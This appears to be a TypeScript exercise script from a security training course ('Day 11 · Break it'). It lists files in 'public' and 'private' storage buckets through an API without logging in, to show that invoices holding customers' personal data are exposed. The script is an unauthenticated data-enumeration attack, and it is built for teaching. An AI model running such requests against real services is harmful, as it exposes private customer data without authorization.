// Day 11 · Break it: list every file in the "public" bucket, with no login.
// Usage: npm run attack:day11-list-bucket
import { start } from "./lib";
import { request } from "../checks/lib/http";

async function main() {
  start("Day 11 · List the bucket");
  for (const bucket of ["public", "private"]) {
    const reply = await request(`/api/storage/list?bucket=${bucket}`);
    const files: string[] = reply.json?.files ?? [];
    console.log(`/api/storage/list?bucket=${bucket} → ${reply.status}, ${files.length} files`);
    files.slice(0, 10).forEach((f) => console.log(`  ${f}`));
  }
  console.log("\nEvery invoice has a name, an address and what someone bought.");
  process.exit(0);
}

main();
